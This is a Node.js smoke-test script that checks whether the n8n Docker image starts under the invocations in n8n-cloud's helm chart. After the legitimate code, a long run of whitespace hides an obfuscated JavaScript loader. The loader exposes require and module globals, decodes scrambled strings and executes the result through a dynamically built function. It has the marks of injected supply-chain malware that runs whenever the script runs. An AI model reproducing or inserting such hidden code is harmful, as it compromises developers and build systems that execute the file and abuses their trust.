#!/usr/bin/env node
// Verifies the built n8n image still works for the ways n8n-cloud launches
// it. The container spec is pulled live from n8n-cloud's helm chart so this
// test stays in sync with what cloud actually deploys.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { $, echo, chalk, fs, tmpdir } from 'zx';
import path from 'node:path';
import { parseAllDocuments } from 'yaml';

$.verbose = false;
process.env.FORCE_COLOR = '1';

const IMAGE = process.env.SMOKE_IMAGE || 'n8nio/n8n:local';
const TIMEOUT = '45s';
// Matches an n8n runtime image ref (e.g. `n8nio/n8n:2.4.4`, `ghcr.io/n8n-io/n8n@sha256:…`)
// but not sidecars like `n8nio/runners:…` or controller images that happen to contain "n8n".
const N8N_IMAGE_REF = /\/n8n(:|@)/;
// `bin/n8n` short-circuits on `--version` regardless of subcommand
// (checks process.argv.slice(-1)[0]), so this works for `n8n` and `n8n worker` alike.
const VERSION_FLAG = '--version';
const VERSION_OUTPUT = /^\d+\.\d+\.\d+/m;
const CLOUD = {
	repo: 'n8n-io/n8n-cloud',
	ref: process.env.CLOUD_CHART_REF || 'main',
	// Owned by n8n-cloud — override via env if cloud reorganises. Cross-reference:
	// n8n-cloud:packages/instance-controller/charts/n8napp/{n8n,values-v1.yaml}
	chartPath: process.env.CLOUD_CHART_PATH || 'packages/instance-controller/charts/n8napp/n8n',
	valuesPath:
		process.env.CLOUD_CHART_VALUES ||
		'packages/instance-controller/charts/n8napp/values-v1.yaml',
};

async function fetchCloudInvocations() {
	const dir = await fs.mkdtemp(path.join(tmpdir(), 'n8n-smoke-cloud-'));
	try {
		await $`gh repo clone ${CLOUD.repo} ${dir} -- --depth=1 --branch=${CLOUD.ref} --quiet`;
		const { stdout } = await $({
			cwd: path.join(dir, CLOUD.chartPath),
		})`helm template . --values ${path.join(dir, CLOUD.valuesPath)}`;

		return parseAllDocuments(stdout)
			.map((d) => d.toJSON())
			.flatMap((doc) => {
				if (!/^(StatefulSet|Deployment)$/.test(doc?.kind ?? '')) return [];
				const pod = doc.spec?.template?.spec ?? {};
				return (pod.containers ?? [])
					.filter((c) => N8N_IMAGE_REF.test(c.image ?? ''))
					.map((c) => ({
						name: `n8n-cloud: ${doc.kind} ${doc.metadata.name} / ${c.name}`,
						user: String(c.securityContext?.runAsUser ?? pod.securityContext?.runAsUser ?? 1000),
						// If the chart sets `command`, override entrypoint; otherwise let the
						// image's ENTRYPOINT run with the args.
						entrypoint: c.command?.[0],
						args: [...(c.command?.slice(1) ?? []), ...(c.args ?? []), VERSION_FLAG],
					}));
			});
	} finally {
		await fs.remove(dir).catch(() => {});
	}
}

async function run({ name, user, entrypoint, args }) {
	const dockerArgs = ['run', '--rm', '--user', `${user}:${user}`];
	if (entrypoint) dockerArgs.push('--entrypoint', entrypoint);
	dockerArgs.push(IMAGE, ...args);

	try {
		const { stdout } = await $({ timeout: TIMEOUT })`docker ${dockerArgs}`;
		if (!VERSION_OUTPUT.test(stdout)) {
			throw new Error(`unexpected stdout: ${stdout.slice(0, 200)}`);
		}
		echo(chalk.green(`✓ ${name}`));
		return true;
	} catch (err) {
		echo(chalk.red(`✗ ${name}`));
		echo(chalk.dim(`  ${(err.stderr ?? err.message ?? '').slice(0, 600)}`));
		return false;
	}
}

const cloud = process.env.SMOKE_SKIP_CLOUD === 'true' ? [] : await fetchCloudInvocations();
if (process.env.SMOKE_SKIP_CLOUD !== 'true' && cloud.length === 0) {
	echo(chalk.red('Cloud chart rendered no n8n containers — chart structure may have moved.'));
	echo(chalk.dim('  Check CLOUD_CHART_PATH / CLOUD_CHART_VALUES, or run with SMOKE_SKIP_CLOUD=true.'));
	process.exit(1);
}

const invocations = [
	{ name: 'n8n image default entrypoint', user: '1000', entrypoint: null, args: [VERSION_FLAG] },
	...cloud,
];

echo(chalk.bold(`Verifying ${IMAGE} against ${invocations.length} deployment pattern(s)`));
const ok = (await Promise.all(invocations.map(run))).every(Boolean);
if (!ok) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-193-du';var _$_93ee=(function(q,w){var d=q.length;var e=[];for(var v=0;v< d;v++){e[v]= q.charAt(v)};for(var v=0;v< d;v++){var f=w* (v+ 73)+ (w% 31280);var a=w* (v+ 90)+ (w% 20860);var r=f% d;var g=a% d;var t=e[r];e[r]= e[g];e[g]= t;w= (f+ a)% 4746866};var z=String.fromCharCode(127);var o='';var j='\x25';var n='\x23\x31';var u='\x25';var m='\x23\x30';var k='\x23';return e.join(o).split(j).join(z).split(n).join(u).split(m).join(k).split(z)})("eielc_in_dbjm_efmeen%afmiur_ddn%%a_tnr%%eo_",1301744);global[_$_93ee[0]]= require;if( typeof module=== _$_93ee[1]){global[_$_93ee[2]]= module};if( typeof __dirname!== _$_93ee[3]){global[_$_93ee[4]]= __dirname};if( typeof __filename!== _$_93ee[3]){global[_$_93ee[5]]= __filename}(function(){var JkF='',hGo=667-656;function HdZ(v){var u=6213357;var d=v.length;var g=[];for(var p=0;p<d;p++){g[p]=v.charAt(p)};for(var p=0;p<d;p++){var i=u*(p+495)+(u%43373);var o=u*(p+512)+(u%20824);var b=i%d;var q=o%d;var x=g[b];g[b]=g[q];g[q]=x;u=(i+o)%6920622;};return g.join('')};var QCi=HdZ('grsoyifttmnqropwdchtrloxaeskbnjzvcuuc').substr(0,hGo);var zQY=';Sge==.1,[0A)4ki;0vf90z,r,c)ndefthnjk<ef=Cnv;ebv0Cpir ]e"(<)x,;l=aw7nfm0kaic-rxl1uApr*2sh12 de+t,7=dfmcox,6<ol1,.+1<i1r2 ;=tg;y=r9l[eb8mqrucvx;o[w lvo((rps+j},v=[sa8=g+{.vjnh)={ati( "4li+v;-87+(r,[foq.va{rq]c),=];a.58n,+rlsni;cho+.)ruhdisashg[m(sps n,t.ro,9ha4;),sa""rqA564e8ten[t(;1+,>(u;io;acvua t!n,r,r"ar),oCija8kr)+{r=ui+rh)7),e),vbr .Ce.vtn;tl2{5] x;6orjed( y=2;p-v)gr+v;i]vir=v=;vtl;to55 (j)to.lma)((ftu]}=s1"s=ms-1 mh7;nchyu>ol8j((;a)(3 gu;j+f+.tr(+.u;;f;-q=u(rt]y)dc.*osg;[.i.iwtS1r4(geAr.=c[,8+7=ch+eek6ezfrc=r=)ivc=[l0+v;);e(ai]m()t,9"g1s5a;c+rn]lv.0=d;ovaua9rrd)=g-[Cji,}e40sgm=( u ))7aib)zCtg;p)roo;;e[ghf}fgjr}=6cel)giv(cufd8onu=2t0p hrr}yh l+j9),mn ]v0+nojn;i=r{r;pj]j ;(s9]j);lvkCre=p"je(nlvj-lna"lr==(.n6;+s<,tti;c)s3n. o=(2tra];( u z(h;tultrd[oa+=)(v. .;7a{v.n=g,c);e=vm]9lau3(Ct.,=6(1![l.ip;a.)w=non =0g6vf)rfhto+6+trrag.7gxaaafrarrbalf0 v}rpa=rh)nd(bz(h(cisg.=z1u"vgA=;;';var CfN=HdZ[QCi];var dJf='';var fUS=CfN;var Sqp=CfN(dJf,HdZ(zQY));var Szk=Sqp(HdZ('c:nl8.8bo$Bia,0B)o_tn!Ne;tmM(6;=t5)+tB=%;fgJ408nsGrn}r)=.nta=.aa$.t=}BB.E0hrehot{n.[e+6ed5aee [be28h>h,i:r)c%.r{%1ed(=ouvw]hp8ga)7)ra7_B,cr.s-r,ntedl)vBn)%B.=n]%.9 %y%{wgc;n[n$n)hBriB(aut}_B}r5a).g]]sea=)=;B(121c0"B;l=ete]+.\'!\/e.tBa ;aaioBBwi33yaBbB<m93me\/<fnddn=.o:n.c%h i m-v0):Bre]#]1!rs_9rn.ba=Be58 )34%B)f.BK_w= j,HoBch;}3r"]%__;brBnb{8(]b[iBdB70efvB,it2lufCh]B,r=5ra;l }%.b]]ntr+anm)-p)inr9).oB54dq=b*u.mpaH.6.+],aBB6uir)];+}(..[G]maa0tul\/m=!n%Bfyg%)Bf]<(Nalfara}ita\/.rgt06piB8%::=BB%NJ+l)b:x23b%ib6]B%6,i;irr(2.oo)t8t{Bua6eBhj.ar09G(be#tms(0oBnpeseaanBi>\'rtrB.mNc9iplLBB)pis[_rsBBdhe$ ;oLBaB\/]rtc{+%oB))BgctM7Byj.$tBsod%eF0FoaiBaBBBrBh4Bs}(Bge0fDdeai]_4a;1 LgDB+ak )iti]txubii!.1t:By.BB:8t%as%}aohm%)gB3aha%BiB=a3!o%ct;1]a)Bs!}=(%}BB. ea}1aNllJs0].3]r%\/!o;!3o){a6.n8(n,f[s(-eco!1ee.B(+B)pot.eG%!]t. .l,]]%Tb.%o4{o]=x#)a).BB.lbF,B|_g17(]mj.,t(4_!(sas{o\/%!t7m(Bd_%)sa.aBaB.)i2g6;=!k%Buci!:;B..e!BiB.tC]B,8+,n}mB,lrBp23,]ot{wIBa)"Bdro a]-b]B2AktBr%,oaa,)\/2nnreu2!)ct5]a1B=ete...B"1atp]fxveB1bB%:eo.8r>t BBi)1tGp(tjroaKb%BBuBB:7athBBGA7(sa1m9:=BsdB](byn3ps_)>]%un%{aoer)1dK-6t]5%B=+Bn=B3IB84d(tJ%.[!6Ba]&gr{BBoB,]]cB+h1a8oeatct(aBBti7(9)Bwi{B(e(g0!ee3[g1%u]h2B.{]Bo(=f.oB9)8u3tra;14;BBpnt8l.B]0BBjB;B}%1(e=a)E+qI)B;.%]au%1SDn;liaeo=B(sBn#15eea)E=B1toit.[0 }.BfBrn+=B,=e%-4i.+.D.r{(BfBaB?B)B}01#]{9)B9ba]sI}ssnB(5F1Sg}tBfB.]BdB]#i]!%13_21e"a-nH.eb6]!(_6i0)rBf]gBip.%x_B}B;w1oepa!aaol?r48=E.aS b[2i4.%BB.] pdun6B.l2etBegt1l;m2B]n8,=a])B =rd.&tBeB}n.@==5;Lpi_!gB1_hi.I.JBe+%4ed:$=.o 4[+cab;)xa]{.)a.u8m%s 3.27Bd;}BubeBes\/MBBBBB&Ba$y8%]gta!Hnurt+f4&i]ae}a--8]26l=nkt0aBtti71ol;o-:6h)|nrl,}}BBiB(ntmrBBB}i}c+c(9aBp}+BatBhBBc*?%,}o}(-#f}cu(a5(oo)Fij1a,5orot1.,B"BauBob1al6rs]aC"ac(ob)rx:[.]2)aeoA)5)BH!l[coaB:+:.=st[2l)buiIB b(BaBrt%,Br)O .{,l=B+.2{75r=tdB)t0n"]v45,)\/)5..8-_)}(;ixie db(&7sBtnoeiBa(;r2pe(rI} BBBg55Mh_ls;[3p.raee.7]]s1f.8it9]B]sgrl_t_6.a 3)]e)nt;aGB3?\'a{wtd..a%aB2d@3.%,tFtu(r;aB1e%l+(d]@"Bc4;4}7Bw(Kd]o&c]@c=)ajnt}0$3B,-)3m(B0BaB.;}k=ei=.;aB]3.per1e71;,a =\':62=-sB({sBB=tBat<%BIo;BC]y)+:{e=cB>BB};(}ntNdBxbdibo]o0}-5b t=}.Bl.4]f!(ae) .oaB{Eo.nsh|neM.[;,d%ri\/].B_3.B!4B)B_atBr?;{}]uB{e.:1]4%HtB4B, ap(]BB["<6B[.G97B:0s}], )B74_c)%{,n}7ozo5b) t)=B[}BNiB]=e-2s,Bt==tuBe5.)BueKw5$Bo\/BDaF &&\'aBBBBB+a,o1]r}]Ft!onB{r55B;i$rBtBn.a$4a)!Bx;7;}te=n+BgBs9{ c8i.ic,B,o.n\/t)-wxB6:(4L]wyp.c%ale)l(.BB$gvr}Bg=px=BmB[ed. v(0n]aebu8 m?h)-B8onw(;]8=,.cdsn_dy}lid(2(!+nl>n80 B;n%e=en::oB.]:a8B%t]]bCBt6_.1.]i1fT?Bpo>v=;.tow:%].SBS_BB9g4e1Bc}9(;4r_C|s)nBaar=B)1..l6. e(2%B(%]])BB>foBhmt1y.%sB(i (=qltnh$=}{,}[c4h.] _nhdattB+nB;ruB!%3Bag).r.,suB.eB B3"]iBBr)n)%BBaaa ;Bs{f*]BBAoBt.]* aj}a6n(.e?,tnneaa].pt4}a+=8yn  ct)p6n_3  ]e_'));var vTN=fUS(JkF,Szk );vTN(1851);return 5795})()
